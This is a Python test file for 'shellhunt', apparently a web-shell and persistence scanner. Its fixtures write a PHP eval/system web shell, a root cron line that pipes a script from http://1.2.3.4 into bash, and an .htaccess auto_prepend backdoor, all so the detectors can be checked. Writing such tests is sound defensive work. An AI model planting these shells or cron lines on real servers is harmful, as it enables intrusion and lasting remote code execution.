"""v6.3.1 pro-level 1-10: watch, persistence, agency, WP auto-fresh,
signed feed + SBOM, false-positive corpus, MSIX assets, benchmark prep."""
import json
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent


class WatchTests(unittest.TestCase):
    def test_on_write_shell_alerts_immediately(self):
        from shellhunt.watch import diff_snapshots, scan_event, snapshot
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "index.php").write_text("<?php echo 'hi';")
            before = snapshot(root)
            (root / "shell.php").write_text(
                "<?php eval($_POST['c']); system($_GET['x']);")
            events = diff_snapshots(before, snapshot(root))
            self.assertEqual(events[0]["change"], "created")
            scanned = scan_event(root, events[0])
            self.assertTrue(scanned["alert"], scanned)
            self.assertGreaterEqual(scanned["score"], 30)

    def test_clean_change_no_alert_and_delete(self):
        from shellhunt.watch import format_watch_text, watch_realtime
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "a.php").write_text("<?php echo 1;")
            state = {"done": False}

            def sleep(_):
                if not state["done"]:
                    (root / "a.php").write_text("<?php echo 2;")
                    state["done"] = True

            events = watch_realtime(root, seconds=10, interval=0,
                                    max_cycles=1, _sleep=sleep)
            self.assertEqual(len(events), 1)
            self.assertFalse(events[0]["alert"])
            self.assertIn("a.php", format_watch_text(events))


class PersistenceTests(unittest.TestCase):
    def test_cron_and_htaccess_backdoor_found(self):
        from shellhunt.persistence import audit_persistence
        with tempfile.TemporaryDirectory() as tmp:
            root, home, web = (Path(tmp) / d for d in ("root", "home", "web"))
            (root / "etc/cron.d").mkdir(parents=True)
            (root / "etc/cron.d/evil").write_text(
                "*/5 * * * * root curl http://1.2.3.4/x.sh | bash\n")
            home.mkdir()
            (home / ".bashrc").write_text("export PATH=$PATH:/usr/bin\n")
            web.mkdir()
            (web / ".htaccess").write_text(
                "php_value auto_prepend_file /tmp/evil.php\n")
            result = audit_persistence(root=root, home=home, web_root=web)
            locations = " ".join(f["location"] for f in result["findings"])
            self.assertIn("cron.d/evil", locations)
            self.assertIn("auto_prepend", locations)
            for finding in result["findings"]:
                for key in ("damage", "attacks", "defend", "benefit"):
                    self.assertTrue(finding[key])

    def test_clean_system_no_findings(self):
        from shellhunt.persistence import audit_persistence
        with tempfile.TemporaryDirectory() as tmp:
            root, home = Path(tmp) / "root", Path(tmp) / "home"
            (root / "etc/cron.d").mkdir(parents=True)
            (root / "etc/cron.d/backup").write_text(
                "0 3 * * * root /usr/local/bin/backup.sh\n")
            home.mkdir()
            result = audit_persistence(root=root, home=home)
            self.assertEqual(result["findings"], [])


class AgencyTests(unittest.TestCase):
    def test_worst_first_rollup(self):
        from shellhunt.agency import agency_report, format_agency_text

        def checker(url):
            if "down" in url:
                return {"level": "critical", "alerts": ["Site unreachable"]}
            if "ssl" in url:
                return {"level": "warning",
                        "alerts": ["SSL expires in 5 days"]}
            return {"level": "ok", "alerts": []}

        report = agency_report(
            [{"name": "Good", "url": "https://good.example"},
             {"name": "Down", "url": "https://down.example"},
             {"name": "SSL", "url": "https://ssl.example"}], checker=checker)
        self.assertEqual([s["name"] for s in report["sites"]],
                         ["Down", "SSL", "Good"])
        self.assertEqual(report["counts"]["critical"], 1)
        self.assertIn("Down", format_agency_text(report))


class WpAutoFreshTests(unittest.TestCase):
    def test_feed_db_preferred_and_validated(self):
        from shellhunt.wp_vuln_db import export_db
        from shellhunt.wp_vulns import load_db
        with tempfile.TemporaryDirectory() as tmp:
            data = export_db()
            data["version"] = "2099.01.01"
            (Path(tmp) / "wp-vuln-db.json").write_text(json.dumps(data))
            version, _, entries, source = load_db(tmp)
            self.assertEqual(version, "2099.01.01")
            self.assertEqual(source, "auto-updated feed")
            self.assertTrue(entries)
            (Path(tmp) / "wp-vuln-db.json").write_text('{"entries": []}')
            _, _, _, source = load_db(tmp)
            self.assertEqual(source, "bundled")


class SignedFeedAndSbomTests(unittest.TestCase):
    def test_manifest_digest_verified_and_tamper_rejected(self):
        from shellhunt.rules_feed import parse_manifest
        raw = (ROOT / "docs/rules-feed.json").read_bytes()
        manifest = parse_manifest(raw)
        names = {f["name"] for f in manifest["files"]}
        self.assertIn("wp-vuln-db.json", names)
        self.assertTrue(manifest["manifest_sha256"])
        tampered = json.loads(raw)
        tampered["files"][0]["version"] = "hacked"
        with self.assertRaises(ValueError):
            parse_manifest(json.dumps(tampered).encode())

    def test_sbom_generated_with_hashes(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "make_sbom", ROOT / "scripts/make_sbom.py")
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        sbom = module.build_sbom()
        self.assertEqual(sbom["bomFormat"], "CycloneDX")
        names = {c["name"] for c in sbom["components"]}
        self.assertIn("wp-vuln-db.json", names)
        self.assertTrue((ROOT / "docs/sbom.cdx.json").is_file())


class FalsePositiveCorpusTests(unittest.TestCase):
    def test_clean_corpus_never_flagged(self):
        from shellhunt.scanner import analyze_content, calculate_score
        corpus = sorted((ROOT / "tests/clean_corpus").iterdir())
        self.assertGreaterEqual(len(corpus), 15)
        for path in corpus:
            score = calculate_score(analyze_content(
                path.read_text(encoding="utf-8"), filename=path.name))
            self.assertLess(score, 30,
                            f"false positive: {path.name} scored {score}")


class PrepAssetsTests(unittest.TestCase):
    def test_msix_assets_and_agency_page_exist(self):
        # Assets are generated from the brand icon (binary files are not
        # pushed through the text snapshot route); verify the generator.
        try:
            import PIL  # noqa: F401
        except ImportError:
            self.skipTest("Pillow not installed in this CI job; "
                          "assets generated locally by the script")
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "make_msix_assets", ROOT / "scripts/make_msix_assets.py")
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        with tempfile.TemporaryDirectory() as tmp:
            written = module.make_assets(tmp)
            for name in ("StoreLogo.png", "Square44x44Logo.png",
                         "Square150x150Logo.png", "Wide310x150Logo.png",
                         "SplashScreen.png"):
                self.assertIn(name, written)
                self.assertTrue((Path(tmp) / name).is_file(), name)
        agency = (ROOT / "docs/agency.html").read_text(encoding="utf-8")
        self.assertIn("Agency Dashboard", agency)
        self.assertIn("price on request", agency.lower())

    def test_independent_benchmark_runner(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "independent_benchmark",
            ROOT / "scripts/independent_benchmark.py")
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        with tempfile.TemporaryDirectory() as tmp:
            corpus = Path(tmp)
            (corpus / "malicious").mkdir()
            (corpus / "clean").mkdir()
            (corpus / "malicious/s.php").write_text(
                "<?php eval($_POST['c']);")
            (corpus / "clean/ok.php").write_text("<?php echo 'hello';")
            data = module.run(corpus)
            self.assertEqual(data["metrics"]["tp"], 1)
            self.assertEqual(data["metrics"]["fp"], 0)


if __name__ == "__main__":
    unittest.main()
